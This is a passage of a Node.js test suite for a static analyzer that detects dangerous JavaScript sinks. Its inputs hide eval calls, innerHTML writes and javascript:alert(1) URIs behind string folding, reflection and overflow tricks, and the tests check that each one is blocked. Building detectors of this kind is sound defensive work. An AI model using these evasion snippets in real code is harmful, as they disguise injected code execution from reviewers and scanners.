'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const acorn = require('acorn');

const { analyzeModuleGraph, analyzeEstreeProgram } = require('../../packages/sdk/src/js-sink-analyzer');
const { verifyRemoteBundleAst } = require('../../scripts/build-remote');

function analyzeFiles(files, entryKey = 'index.js') {
  const map = new Map();
  for (const [key, src] of Object.entries(files)) {
    map.set(key, { buf: Buffer.from(src, 'utf8') });
  }
  return analyzeModuleGraph(map, entryKey, { acorn });
}

function analyzeSingle(source) {
  return analyzeFiles({ 'index.js': source }, 'index.js');
}

function analyzeProgram(source) {
  const ast = acorn.parse(source, { ecmaVersion: 'latest', sourceType: 'script' });
  return analyzeEstreeProgram(ast);
}

function makeCallableOverflowDecls(fnName = 'fn', bodyExpr = "g('1', 0);") {
  const defs = Array.from({ length: 13 }, (_, i) => `function f${i}(g) { ${i === 12 ? bodyExpr : 'void g;'} }`).join('\n');
  const branches = Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) ${fnName} = f${i};`).join('\n');
  return `${defs}\nlet ${fnName} = f0;\n${branches}`;
}

test('js-sink-analyzer: regex union/constructor overflow, invalid regex syntax, match meta-call, and split separator/limit edges', () => {
  // 1. Regex candidate union exceeding MAX_REGEX_VALS (4) must mark fold overflow and fail closed at sink
  const regexUnionOverflow = analyzeSingle(`
    let rx = /a/;
    if (c === 1) rx = /b/;
    if (c === 2) rx = /c/;
    if (c === 3) rx = /d/;
    if (c === 4) rx = /x/;
    const k = 'xval'.replace(rx, 'e');
    window[k]('1');
  `);
  assert.equal(regexUnionOverflow.ok, false, '5-way regex union overflow must fail closed on privileged sink');

  // 2. new RegExp cartesian overflow (>4 pattern/flag pairs) must fail closed on privileged sink
  const newRegExpOverflow = analyzeSingle(`
    let pat = 'a';
    if (c === 1) pat = 'b';
    if (c === 2) pat = 'c';
    let fl = '';
    if (d === 1) fl = 'i';
    if (d === 2) fl = 'g';
    const rx = new RegExp(pat, fl);
    const k = 'eval'.replace(rx, 'x');
    window[k]('1');
  `);
  assert.equal(newRegExpOverflow.ok, false, 'new RegExp (>4 pattern x flag pairs) must mark fold overflow and fail closed');

  // 3. Invalid RegExp syntax in match/exec (e.g., out-of-order range '[z-a]' throwing SyntaxError in new RegExp) must fail closed
  const badRegexMatch = analyzeSingle(`
    const rx = new RegExp('[z-a]');
    const parts = 'eval'.match(rx);
    window[parts[0]]('1');
  `);
  assert.equal(badRegexMatch.ok, false, 'invalid regex range SyntaxError in match must fail closed on sink');

  const unclosedRegexMatch = analyzeSingle(`
    const rx = new RegExp('[unclosed');
    const parts = 'eval'.match(rx);
    window[parts[0]]('1');
  `);
  assert.equal(unclosedRegexMatch.ok, false, 'unclosed regex in match must fail closed on sink');

  // 4. String.prototype.match meta-call with string pattern (coerced to RegExp) must resolve and block sink
  const strProtoMatchCall = analyzeSingle(`
    const res = String.prototype.match.call('prefix_eval_suffix', 'ev..');
    window[res[0]]('1');
  `);
  assert.equal(strProtoMatchCall.ok, false, 'String.prototype.match.call with string pattern must resolve matched sink key');

  // 5. Regex match candidate cap overflow (>12 candidates across base strings x regexes) must fail closed
  const matchCapOverflow = analyzeSingle(`
    let base = 'a0';
    if (c === 1) base = 'a1';
    if (c === 2) base = 'a2';
    if (c === 3) base = 'a3';
    if (c === 4) base = 'a4';
    let rx = /a\\d/;
    if (d === 1) rx = /[a-z]\\d/;
    if (d === 2) rx = /\\w+/;
    if (d === 3) rx = /.+/;
    const matched = base.match(rx);
    window[matched[0]]('1');
  `);
  assert.equal(matchCapOverflow.ok, false, 'match candidate overflow (>12) must mark fold overflow and fail closed');

  // 6. split() with unresolved separator, partially unresolved union separator, and static/unresolved limit
  const splitUnresolvedSep = analyzeSingle(`
    const sep = globalThis.unknownSep;
    const parts = 'ev|al'.split(sep);
    window[parts[0]]('1');
  `);
  assert.equal(splitUnresolvedSep.ok, false, 'split with unresolved separator must fail closed');

  const splitPartialUnionSep = analyzeSingle(`
    const parts = 'ev,al'.split(cond ? ',' : globalThis.unknownSep);
    window[parts[0]]('1');
  `);
  assert.equal(splitPartialUnionSep.ok, false, 'split with partially unresolved separator union must fail closed');
  assert.ok(
    splitPartialUnionSep.violations.some((v) => v.includes('Forbidden truncated computed property sink')),
    `expected truncated computed property sink, got ${JSON.stringify(splitPartialUnionSep.violations)}`
  );

  const splitValidLimit = analyzeSingle(`
    const parts = 'ev,al,extra'.split(',', 2);
    window[parts.join('')]('1');
  `);
  assert.equal(splitValidLimit.ok, false, 'split with static numeric limit must fold and block eval sink');

  const splitUnresolvedLimit = analyzeSingle(`
    const lim = globalThis.unknownLimit;
    const parts = 'ev,al'.split(',', lim);
    window[parts.join('')]('1');
  `);
  assert.equal(splitUnresolvedLimit.ok, false, 'split with unresolved limit must fail closed');

  const splitNonStringSepMeta = analyzeSingle(`
    const parts = String.prototype.split.call('ev,al', {});
    window[parts[0]]('1');
  `);
  assert.equal(splitNonStringSepMeta.ok, false, 'String.prototype.split.call with non-coercible object separator must fail closed');

  const splitOverflowLimit = analyzeSingle(`
    const deep = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"lim":2}}}}}}');
    const parts = 'ev,al,x'.split(',', deep.a.b.c.d.e.lim);
    window[parts.join('')]('1');
  `);
  assert.equal(splitOverflowLimit.ok, false, 'split with fold-overflow limit argument must fail closed');

  // 7. Benign match/split usage with safe non-sink target must pass
  const benignMatchSplit = analyzeSingle(`
    const parts = 'alpha,beta,gamma'.split(',', 2);
    const hits = String.prototype.match.call('hello-123', '[a-z]+');
    module.exports = { parts, hits };
  `);
  assert.equal(benignMatchSplit.ok, true, `benign split/match must pass: ${JSON.stringify(benignMatchSplit.violations)}`);
});

test('js-sink-analyzer: JSON.parse and JSON.stringify depth, key-cap, string-length, and non-exact overflow boundaries', () => {
  // 1. JSON.parse on unresolved / non-exact string must fail closed when reaching privileged sink
  const parseUnresolved = analyzeSingle(`
    const raw = '{"k":"' + globalThis.dynamicTail + '"}';
    const parsed = JSON.parse(raw);
    window[parsed.k]('1');
  `);
  assert.equal(parseUnresolved.ok, false, 'JSON.parse on non-exact dynamic string must fail closed at sink');

  // 2. JSON.parse on object with >48 keys (MAX_OBJ_KEYS) must spill to overflow slot and fail closed
  const manyProps = Object.fromEntries(Array.from({ length: 52 }, (_, i) => [`k${i}`, i === 51 ? 'eval' : `v${i}`]));
  const parseManyKeys = analyzeSingle(`
    const parsed = JSON.parse(${JSON.stringify(JSON.stringify(manyProps))});
    window[parsed.k51]('1');
  `);
  assert.equal(parseManyKeys.ok, false, 'JSON.parse object with >48 keys must spill into overflow and fail closed');

  // 3. JSON.parse nested deeper than depth 4 must mark FOLD_OVERFLOW and fail closed
  const parseDeepJson = analyzeSingle(`
    const parsed = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"f":"eval"}}}}}}');
    window[parsed.a.b.c.d.e.f]('1');
  `);
  assert.equal(parseDeepJson.ok, false, 'JSON.parse nested deeper than depth 4 must mark fold overflow and fail closed');

  // 4. JSON.parse string exceeding MAX_FOLD_STRING_LEN (4096) must mark FOLD_OVERFLOW and fail closed
  const longVal = 'a'.repeat(4105);
  const parseLongStr = analyzeSingle(`
    const parsed = JSON.parse(${JSON.stringify(JSON.stringify({ big: longVal }))});
    window[parsed.big]('1');
  `);
  assert.equal(parseLongStr.ok, false, 'JSON.parse string >4096 chars must mark fold overflow and fail closed');

  // 5. JSON.stringify on object/array carrying FOLD_OVERFLOW directly must propagate overflow and fail closed
  const arr50 = Array.from({ length: 50 }, (_, i) => i).join(', ');
  const stringifyOverflow = analyzeSingle(`
    const bigArr = [${arr50}];
    const serialized = JSON.stringify(bigArr);
    window[serialized]('1');
  `);
  assert.equal(stringifyOverflow.ok, false, 'JSON.stringify on >48-item fold-overflow array must fail closed on sink');

  const parseNonExactPrefix = analyzeSingle(`
    const prefixJson = '{"k":"' + globalThis.tail;
    const parsed = JSON.parse(prefixJson);
    window[parsed]('1');
  `);
  assert.equal(parseNonExactPrefix.ok, false, 'JSON.parse on non-exact prefix string must propagate non-exact flag and fail closed');

  // 6. Benign JSON.parse / JSON.stringify must pass without false positives
  const benignJson = analyzeSingle(`
    const cfg = JSON.parse('{"theme":"dark","count":3}');
    const out = JSON.stringify(cfg, null, 2);
    module.exports = { cfg, out };
  `);
  assert.equal(benignJson.ok, true, `benign JSON roundtrip must pass: ${JSON.stringify(benignJson.violations)}`);
});

test('js-sink-analyzer: slice/splice/with/normalize/replace-callback/TextDecoder/BigInt/URLSearchParams edge boundaries', () => {
  // 1. String.slice with FOLD_OVERFLOW index argument must fail closed
  const sliceOverflowArg = analyzeSingle(`
    const deep = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"n":2}}}}}}');
    const s = 'xxeval'.slice(deep.a.b.c.d.e.n);
    window[s]('1');
  `);
  assert.equal(sliceOverflowArg.ok, false, 'string slice with fold-overflow index must fail closed');

  // 2. String-pattern replace()/replaceAll() callback with bound special tag or multi-match multi-output must mark fold overflow
  const replaceBoundSpecialCb = analyzeSingle(`
    const cb = String.fromCharCode.bind(null, 101);
    const k = 'xval'.replace('x', cb);
    window[k]('1');
  `);
  assert.equal(replaceBoundSpecialCb.ok, false, 'string replace callback with bound special tag must fail closed');

  const replaceMultiMatchMultiFn = analyzeSingle(`
    const cb = cond ? () => 'e' : () => 'v';
    const k = 'xxal'.replaceAll('x', cb);
    window[k]('1');
  `);
  assert.equal(replaceMultiMatchMultiFn.ok, false, 'replaceAll with multi-candidate callback must mark fold overflow');

  // 3. String.normalize() with unresolved or non-coercible form must fail closed; valid NFC must pass
  const normalizeUnresolvedForm = analyzeSingle(`
    const form = globalThis.unknownNormForm;
    const k = 'eval'.normalize(form);
    window[k]('1');
  `);
  assert.equal(normalizeUnresolvedForm.ok, false, 'normalize with unresolved form must fail closed');

  const normalizeNonCoercibleForm = analyzeSingle(`
    const form = {};
    const k = 'eval'.normalize(form);
    window[k]('1');
  `);
  assert.equal(normalizeNonCoercibleForm.ok, false, 'normalize with non-coercible object form must fail closed');

  const normalizeBenign = analyzeSingle(`
    const label = 'cafe'.normalize('NFC');
    module.exports = { label };
  `);
  assert.equal(normalizeBenign.ok, true, `benign normalize('NFC') must pass: ${JSON.stringify(normalizeBenign.violations)}`);

  // 4. Array.prototype.toSpliced / with / slice overflow boundaries
  const spliceCandOverflow = analyzeSingle(`
    let s = 0;
    if (c === 1) s = 1;
    if (c === 2) s = 2;
    if (c === 3) s = 3;
    let d = 0;
    if (e === 1) d = 1;
    if (e === 2) d = 2;
    if (e === 3) d = 3;
    const out = ['a', 'b', 'c', 'd'].toSpliced(s, d, 'eval');
    window[out[0]]('1');
  `);
  assert.equal(spliceCandOverflow.ok, false, 'toSpliced (>12 start x deleteCount candidates) must fail closed');

  const withUnresolvedIdx = analyzeSingle(`
    const idx = globalThis.unknownIdx;
    const out = ['safe', 'ok'].with(idx, 'eval');
    window[out[0]]('1');
  `);
  assert.equal(withUnresolvedIdx.ok, false, 'Array.with with unresolved index must fail closed');

  const withOverflowIdx = analyzeSingle(`
    const deep = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"idx":0}}}}}}');
    const out = ['safe', 'ok'].with(deep.a.b.c.d.e.idx, 'eval');
    window[out[0]]('1');
  `);
  assert.equal(withOverflowIdx.ok, false, 'Array.with with fold-overflow index must fail closed');

  const withManyCandIdxs = analyzeSingle(`
    let a = 0;
    if (c === 1) a = 1;
    if (c === 2) a = 2;
    if (c === 3) a = 3;
    let b = 0;
    if (d === 1) b = 4;
    if (d === 2) b = 8;
    if (d === 3) b = 12;
    const base = ['x','x','x','x','x','x','x','x','x','x','x','x','x','x','x','x'];
    const out = base.with(a + b, 'eval');
    window[out[0]]('1');
  `);
  assert.equal(withManyCandIdxs.ok, false, 'Array.with (>12 candidate indices) must mark fold overflow and fail closed');

  const arrSliceOverflowArg = analyzeSingle(`
    const deep = JSON.parse('{"a":{"b":{"c":{"d":{"e":{"idx":1}}}}}}');
    const out = ['safe', 'eval'].slice(deep.a.b.c.d.e.idx);
    window[out[0]]('1');
  `);
  assert.equal(arrSliceOverflowArg.ok, false, 'Array.slice with fold-overflow index must fail closed');

  // 5. TextDecoder invalid encoding label (RangeError) and >4096 decoded bytes fail closed; valid UTF-8 benign passes
  const badTextDecoder = analyzeSingle(`
    const td = new TextDecoder('invalid-charset-nonexistent');
    const k = td.decode(new Uint8Array([101, 118, 97, 108]));
    window[k]('1');
  `);
  assert.equal(badTextDecoder.ok, false, 'TextDecoder with invalid encoding label must fail closed at sink');

  const benignTextDecoder = analyzeSingle(`
    const td = new TextDecoder('utf-8');
    const label = td.decode(new Uint8Array([111, 107]));
    module.exports = { label };
  `);
  assert.equal(benignTextDecoder.ok, true, `benign TextDecoder must pass: ${JSON.stringify(benignTextDecoder.violations)}`);

  // 6. BigInt invalid syntax string in numeric folding and URLSearchParams handling must not crash analysis
  const badBigInt = analyzeSingle(`
    const b = BigInt('not-a-valid-bigint') + 1n;
    const label = String(b);
    module.exports = { label };
  `);
  assert.equal(badBigInt.ok, true, 'invalid BigInt literal in arithmetic folding must not crash analyzer');

  const searchParamsSink = analyzeSingle(`
    const sp = new URLSearchParams('fn=eval');
    window[sp.get('fn')]('1');
  `);
  assert.equal(searchParamsSink.ok, false, 'URLSearchParams static query extraction must block eval sink');
});

test('js-sink-analyzer: URL protocol equality guard narrowing passes safe http/https and rejects mutation or unsafe protocol', () => {
  // 1. Valid const new URL + protocol === 'https:' || 'http:' === protocol narrows href even for untrusted union input
  const safeNewUrlGuard = analyzeSingle(`
    function sanitizeUrl(raw) {
      const u = new URL(raw);
      if (u.protocol === 'https:' || 'http:' === u.protocol) {
        return u.href;
      }
      return '';
    }
    const a = document.createElement('a');
    a.href = sanitizeUrl(cond ? 'https://safe.example' : 'javascript:alert(1)');
  `);
  assert.equal(safeNewUrlGuard.ok, true, `safe new URL protocol guard must pass: ${JSON.stringify(safeNewUrlGuard.violations)}`);

  // 2. Valid const URL.parse + logical && guard narrows href safely
  const safeUrlParseAndGuard = analyzeSingle(`
    function sanitizeUrl(raw) {
      const u = URL.parse(raw);
      if (u && u.protocol === 'https:') {
        return u.href;
      }
      return '';
    }
    const a = document.createElement('a');
    a.href = sanitizeUrl(cond ? 'https://safe.example' : 'javascript:alert(1)');
  `);
  assert.equal(safeUrlParseAndGuard.ok, true, `safe URL.parse && protocol guard must pass: ${JSON.stringify(safeUrlParseAndGuard.violations)}`);

  // 3. Assigning a property on u inside the guarded block invalidates narrowing (even for non-protocol mutation)
  const mutatedPropBypass = analyzeSingle(`
    function unsafeSanitize(raw) {
      const u = new URL(raw);
      if (u.protocol === 'https:') {
        u.pathname = '/redirect';
        return u.href;
      }
      return '';
    }
    const a = document.createElement('a');
    a.href = unsafeSanitize(cond ? 'https://safe.example' : 'javascript:alert(1)');
  `);
  assert.equal(mutatedPropBypass.ok, false, 'mutating u inside guarded branch must invalidate narrowing');
  assert.ok(
    mutatedPropBypass.violations.some((v) => v.includes('Forbidden dangerous URI assignment sink: href')),
    `expected href URI sink violation, got ${JSON.stringify(mutatedPropBypass.violations)}`
  );

  // 4. Passing u as a call argument inside the guarded block invalidates narrowing even if helper is opaque
  const passedToHelperBypass = analyzeSingle(`
    function touch(obj) { void obj; }
    function unsafeSanitize(raw) {
      const u = new URL(raw);
      if (u.protocol === 'https:') {
        touch(u);
        return u.href;
      }
      return '';
    }
    const a = document.createElement('a');
    a.href = unsafeSanitize(cond ? 'https://safe.example' : 'javascript:alert(1)');
  `);
  assert.equal(passedToHelperBypass.ok, false, 'passing URL instance to a call inside guarded branch must invalidate narrowing');
  assert.ok(
    passedToHelperBypass.violations.some((v) => v.includes('Forbidden dangerous URI assignment sink: href')),
    `expected href URI sink violation, got ${JSON.stringify(passedToHelperBypass.violations)}`
  );

  // 5. Guarding against an unsafe protocol ('javascript:') must NOT narrow as safe
  const unsafeProtoCheck = analyzeSingle(`
    function badGuard(raw) {
      const u = new URL(raw);
      if (u.protocol === 'javascript:') {
        return u.href;
      }
      return '';
    }
    const a = document.createElement('a');
    a.href = badGuard(cond ? 'https://safe.example' : 'javascript:alert(1)');
  `);
  assert.equal(unsafeProtoCheck.ok, false, 'guard checking javascript: protocol must fail closed on a.href');
  assert.ok(
    unsafeProtoCheck.violations.some((v) => v.includes('Forbidden dangerous URI assignment sink: href')),
    `expected href URI sink violation, got ${JSON.stringify(unsafeProtoCheck.violations)}`
  );
});

test('js-sink-analyzer: TypedArray prototype mutators, bound meta container mutators, Set overflow, unresolved spread, and object key-cap overflow', () => {
  // 1. Object.getPrototypeOf(Uint8Array) & TypedArray prototype mutators via direct .call and Reflect.apply
  const typedArrProtoSet = analyzeSingle(`
    const buf = new Uint8Array([115, 97, 102, 101]);
    const taCtor = Object.getPrototypeOf(Uint8Array);
    Reflect.apply(taCtor.prototype.set, buf, [[101, 118, 97, 108]]);
    const k = new TextDecoder().decode(buf);
    window[k]('1');
  `);
  assert.equal(typedArrProtoSet.ok, false, 'Reflect.apply on Object.getPrototypeOf(Uint8Array).prototype.set must propagate byte mutation');

  const typedArrInstanceMetaSet = analyzeSingle(`
    const buf = new Uint8Array([115, 97, 102, 101]);
    const setBytes = Function.prototype.call.bind(buf.set);
    setBytes(buf, [101, 118, 97, 108]);
    const k = new TextDecoder().decode(buf);
    window[k]('1');
  `);
  assert.equal(typedArrInstanceMetaSet.ok, false, 'Function.prototype.call.bind(buf.set) must propagate TypedArray mutation');

  const typedArrCtorProtoReverse = analyzeSingle(`
    const buf = new Uint8Array([108, 97, 118, 101]);
    Uint8Array.prototype.reverse.call(buf);
    const k = new TextDecoder().decode(buf);
    window[k]('1');
  `);
  assert.equal(typedArrCtorProtoReverse.ok, false, 'Uint8Array.prototype.reverse.call must propagate byte mutation');

  // 2. Bound Function.prototype.call.bind(Map.prototype.set) mutating Map (static & dynamic key)
  const boundMetaMapSet = analyzeSingle(`
    const m = new Map();
    const mapSet = Function.prototype.call.bind(Map.prototype.set);
    mapSet(m, 'fn', 'eval');
    window[m.get('fn')]('1');
  `);
  assert.equal(boundMetaMapSet.ok, false, 'Function.prototype.call.bind(Map.prototype.set) must propagate Map mutation');

  const boundMetaMapDynKey = analyzeSingle(`
    const m = new Map();
    const mapSet = Function.prototype.call.bind(Map.prototype.set);
    const dynObjKey = {};
    mapSet(m, dynObjKey, 'eval');
    window[m.get(dynObjKey)]('1');
  `);
  assert.equal(boundMetaMapDynKey.ok, false, 'bound Map.prototype.set with non-string key must propagate via weak-key sentinel');

  // 3. Bound Reflect.apply.bind(null, Array.prototype.push) and Set.prototype.add
  const boundReflectArrPush = analyzeSingle(`
    const arr = ['safe'];
    const pushInto = Reflect.apply.bind(null, Array.prototype.push);
    pushInto(arr, ['eval']);
    window[arr[1]]('1');
  `);
  assert.equal(boundReflectArrPush.ok, false, 'Reflect.apply.bind(null, Array.prototype.push) must propagate array mutation');

  const boundMetaSetAdd = analyzeSingle(`
    const s = new Set();
    const addTo = Function.prototype.call.bind(Set.prototype.add);
    addTo(s, 'eval');
    const items = Array.from(s);
    window[items[0]]('1');
  `);
  assert.equal(boundMetaSetAdd.ok, false, 'Function.prototype.call.bind(Set.prototype.add) must propagate Set mutation');

  // 4. Set.add exceeding MAX_ARR_ITEMS (48) spills into OVERFLOW_SLOT.ARR and fails closed
  const setAdds50 = Array.from({ length: 50 }, (_, i) => `s.add('${i === 49 ? 'eval' : `item${i}`}');`).join('\n');
  const setOverflow = analyzeSingle(`
    const s = new Set();
    ${setAdds50}
    const arr = Array.from(s);
    window[arr[49]]('1');
  `);
  assert.equal(setOverflow.ok, false, 'Set with >48 added items must spill to overflow slot and fail closed');

  // 5. Unresolved spread in in-place array mutators (push/splice/unshift) must poison container and fail closed
  const unresolvedSpreadPush = analyzeSingle(`
    const a = ['safe'];
    a.push(...globalThis.dynamicItems);
    window[a[0]]('1');
  `);
  assert.equal(unresolvedSpreadPush.ok, false, 'array.push(...unresolvedSpread) must poison mutated array and fail closed');

  // 6. Object key-cap overflow (>48 keys) on merged object & globalThis back-merge
  const objKeysA = Array.from({ length: 30 }, (_, i) => `a${i}: 'ok${i}'`).join(', ');
  const objKeysB = Array.from({ length: 30 }, (_, i) => `b${i}: '${i === 29 ? 'eval' : `ok${i}`}'`).join(', ');
  const mergedObjOverflow = analyzeSingle(`
    let o = { ${objKeysA} };
    if (cond) o = { ${objKeysB} };
    window[o.b29]('1');
  `);
  assert.equal(mergedObjOverflow.ok, false, 'merging >48 object keys must spill into overflow slot and fail closed');

  const globalWrites52 = Array.from({ length: 52 }, (_, i) => `globalThis.g${i} = '${i === 51 ? 'eval' : `v${i}`}';`).join('\n');
  const globalOverflow = analyzeFiles({
    'helper.js': `
      function seed() {
        ${globalWrites52}
      }
      module.exports = { seed };
    `,
    'index.js': `
      const { seed } = require('./helper.js');
      seed();
      window[globalThis.g51]('1');
    `,
  });
  assert.equal(globalOverflow.ok, false, 'globalThis with >48 back-merged properties must spill to overflow slot and fail closed');
});

test('js-sink-analyzer: Symbol destructuring, class/defineProperty/Reflect.set Symbol keys, and bound-this lexical callee tracking', () => {
  // 1. Destructuring well-known Symbol properties propagates symbol tag to class, defineProperty, and Reflect.set
  const symDestructClass = analyzeSingle(`
    const { toPrimitive } = Symbol;
    class Coercer {
      [toPrimitive]() {
        return 'eval';
      }
    }
    const inst = new Coercer();
    window[inst]('1');
  `);
  assert.equal(symDestructClass.ok, false, 'destructured Symbol.toPrimitive on class method must propagate coercion sink');

  const symDefineProp = analyzeSingle(`
    const obj = {};
    Object.defineProperty(obj, Symbol.toPrimitive, {
      value: () => 'eval',
    });
    window[obj]('1');
  `);
  assert.equal(symDefineProp.ok, false, 'Object.defineProperty with Symbol.toPrimitive must propagate coercion sink');

  const symReflectSet = analyzeSingle(`
    const obj = {};
    Reflect.set(obj, Symbol.toPrimitive, () => 'eval');
    window[obj]('1');
  `);
  assert.equal(symReflectSet.ok, false, 'Reflect.set with Symbol.toPrimitive must propagate coercion sink');

  // 2. Non-arrow function bound with explicit thisRec propagates this.prop to sink
  const boundThisReceiver = analyzeSingle(`
    function getKey() {
      return this.target;
    }
    const bound = getKey.bind({ target: 'eval' });
    window[bound()]('1');
  `);
  assert.equal(boundThisReceiver.ok, false, 'non-arrow function with bound this object must resolve this.target to eval');
});

test('js-sink-analyzer: setter sinks, Reflect.setPrototypeOf, Object.defineProperties dynamic guard, await thenable overflow, and CALLABLE_OVERFLOW dispatchers', () => {
  // 1. Setter assignment sinks: direct specialTag (eval), boundCall (setTimeout.bind), and CALLABLE_OVERFLOW
  const setterSpecialTag = analyzeSingle(`
    const box = {};
    Object.defineProperty(box, 'code', { set: eval });
    box.code = '1';
  `);
  assert.equal(setterSpecialTag.ok, false, 'Object.defineProperty setter with eval must be rejected on assignment');

  const setterBoundCall = analyzeSingle(`
    const box = {};
    Object.defineProperty(box, 'code', { set: window.setTimeout.bind(window) });
    box.code = 'alert(1)';
  `);
  assert.equal(setterBoundCall.ok, false, 'Object.defineProperty setter with bound setTimeout must be rejected on assignment');

  const setterCallableOverflow = analyzeSingle(`
    ${makeCallableOverflowDecls('setterFn')}
    const box = {};
    Object.defineProperty(box, 'run', { set: setterFn });
    box.run = setTimeout;
  `);
  assert.equal(setterCallableOverflow.ok, false, 'setter with 13-function CALLABLE_OVERFLOW must fail closed');
  assert.ok(
    setterCallableOverflow.violations.some((v) => v.includes('Forbidden truncated callable target sink')),
    `expected truncated callable violation, got ${JSON.stringify(setterCallableOverflow.violations)}`
  );

  // 2. Object.defineProperties with empty/dynamic descriptor on privileged target fails closed
  const dynDefPropsWindow = analyzeSingle(`
    const k = globalThis.dynProp;
    Object.defineProperties(window, { [k]: { value: 1 } });
  `);
  assert.equal(dynDefPropsWindow.ok, false, 'Object.defineProperties with dynamic key on window must fail closed');
  assert.ok(
    dynDefPropsWindow.violations.some((v) => v.includes('Forbidden unresolved dynamic descriptor sink: defineProperties')),
    `expected unresolved dynamic descriptor violation, got ${JSON.stringify(dynDefPropsWindow.violations)}`
  );

  // 3. Reflect.setPrototypeOf on privileged object fails closed, while plain object passes
  const reflectSetProtoPriv = analyzeSingle(`
    Reflect.setPrototypeOf(window, {});
  `);
  assert.equal(reflectSetProtoPriv.ok, false, 'Reflect.setPrototypeOf on window must be rejected');
  assert.ok(
    reflectSetProtoPriv.violations.some((v) => v.includes('Forbidden Reflect.setPrototypeOf sink on privileged object')),
    `expected Reflect.setPrototypeOf violation, got ${JSON.stringify(reflectSetProtoPriv.violations)}`
  );

  const reflectSetProtoBenign = analyzeSingle(`
    const plain = {};
    Reflect.setPrototypeOf(plain, null);
    module.exports = { plain };
  `);
  assert.equal(reflectSetProtoBenign.ok, true, `Reflect.setPrototypeOf on plain object must pass: ${JSON.stringify(reflectSetProtoBenign.violations)}`);

  // 4. Reflect.construct with 13-class overflow propagates FOLD_OVERFLOW / CALLABLE_OVERFLOW
  const cls13 = Array.from({ length: 13 }, (_, i) => `class K${i} { constructor() { this.m = '${i === 12 ? 'eval' : `ok${i}`}'; } }`).join('\n');
  const selCls13 = Array.from({ length: 13 }, (_, i) => `if (sel === ${i}) C = K${i};`).join('\n');
  const reflectConstructOverflow = analyzeSingle(`
    ${cls13}
    let C = K0;
    ${selCls13}
    const inst = Reflect.construct(C, []);
    window[inst.m]('1');
  `);
  assert.equal(reflectConstructOverflow.ok, false, 'Reflect.construct on 13-class union overflow must fail closed');

  // 5. await thenable with specialTag (eval) or 13-function CALLABLE_OVERFLOW marks FOLD_OVERFLOW
  const awaitThenableOverflow = analyzeSingle(`
    ${makeCallableOverflowDecls('thenFn', "g('eval');")}
    async function run() {
      const val = await { then: thenFn };
      window[val]('1');
    }
    run();
  `);
  assert.equal(awaitThenableOverflow.ok, false, 'await thenable with 13-function overflow must fail closed at sink');

  // 6. CALLABLE_OVERFLOW via .call / .apply / Reflect.apply / tagged template with dangerous sink arguments
  const metaCallOverflow = analyzeSingle(`
    ${makeCallableOverflowDecls('fn')}
    fn.call(window, '1');
  `);
  assert.equal(metaCallOverflow.ok, false, 'CALLABLE_OVERFLOW .call with privileged receiver must fail closed');
  assert.ok(metaCallOverflow.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  const metaApplyOverflowObjArg = analyzeSingle(`
    ${makeCallableOverflowDecls('fn')}
    fn.apply(null, [{ href: 'javascript:alert(1)' }]);
  `);
  assert.equal(metaApplyOverflowObjArg.ok, false, 'CALLABLE_OVERFLOW .apply with nested dangerous URI in object arg must fail closed');
  assert.ok(metaApplyOverflowObjArg.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  const metaCallOverflowCoercedAndPrefix = analyzeSingle(`
    ${makeCallableOverflowDecls('fn')}
    const coercer = { toString() { return 'javascript:alert(1)'; } };
    fn.call(null, coercer);
  `);
  assert.equal(metaCallOverflowCoercedAndPrefix.ok, false, 'CALLABLE_OVERFLOW .call with dangerous coerced toString arg must fail closed');
  assert.ok(metaCallOverflowCoercedAndPrefix.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  const metaCallOverflowPrefixArg = analyzeSingle(`
    ${makeCallableOverflowDecls('fn')}
    const url = 'javascript:' + globalThis.payload;
    fn.call(null, url);
  `);
  assert.equal(metaCallOverflowPrefixArg.ok, false, 'CALLABLE_OVERFLOW .call with dangerous URI prefix arg must fail closed');
  assert.ok(metaCallOverflowPrefixArg.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  const reflectApplyOverflow = analyzeSingle(`
    ${makeCallableOverflowDecls('fn')}
    Reflect.apply(fn, null, [{ url: 'javascript:alert(1)' }]);
  `);
  assert.equal(reflectApplyOverflow.ok, false, 'Reflect.apply on CALLABLE_OVERFLOW with dangerous URI object arg must fail closed');
  assert.ok(reflectApplyOverflow.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  const taggedTemplateOverflow = analyzeSingle(`
    ${makeCallableOverflowDecls('tagFn')}
    tagFn\`javascript:alert(1)\`;
  `);
  assert.equal(taggedTemplateOverflow.ok, false, 'tagged template on CALLABLE_OVERFLOW with dangerous URI quasi must fail closed');
  assert.ok(taggedTemplateOverflow.violations.some((v) => v.includes('Forbidden truncated callable target sink')));

  // 7. CALLABLE_OVERFLOW with benign non-sink arguments via analyzeEstreeProgram (direct AST API check)
  const benignOverflowCall = analyzeProgram(`
    ${makeCallableOverflowDecls('safeFn', 'return g + 1;')}
    safeFn.call(null, 42);
  `);
  assert.equal(benignOverflowCall.ok, true, `benign 13-fn call with primitive number arg must pass: ${JSON.stringify(benignOverflowCall.violations)}`);
});

test('build-remote verifyRemoteBundleAst: static number/string folding catches obfuscated HTML sinks, script creation, and eval calls', () => {
  const cases = [
    ['unary-plus-slice', "document.body['xxinnerHTML'.slice(+2)] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['unary-minus-slice', "document.body['innerHTMLxx'.slice(0, -2)] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['substring-fold', "document.body['xxinnerHTMLyy'.substring(+2, 11)] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['fromCharCode-fold', "globalThis[String.fromCharCode(+101, 118, 97, 108)]('1');", 'FORBIDDEN_GLOBAL_CALL:eval'],
    ['fromCodePoint-fold', "globalThis[String.fromCodePoint(101, 118, 97, 108)]('1');", 'FORBIDDEN_GLOBAL_CALL:eval'],
    ['trim-fold', "document.body['  innerHTML  '.trim()] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['trim-toLowerCase-createElement', "document.createElement('  SCRIPT  '.trim().toLowerCase());", 'FORBIDDEN_SCRIPT_ELEMENT_CREATE'],
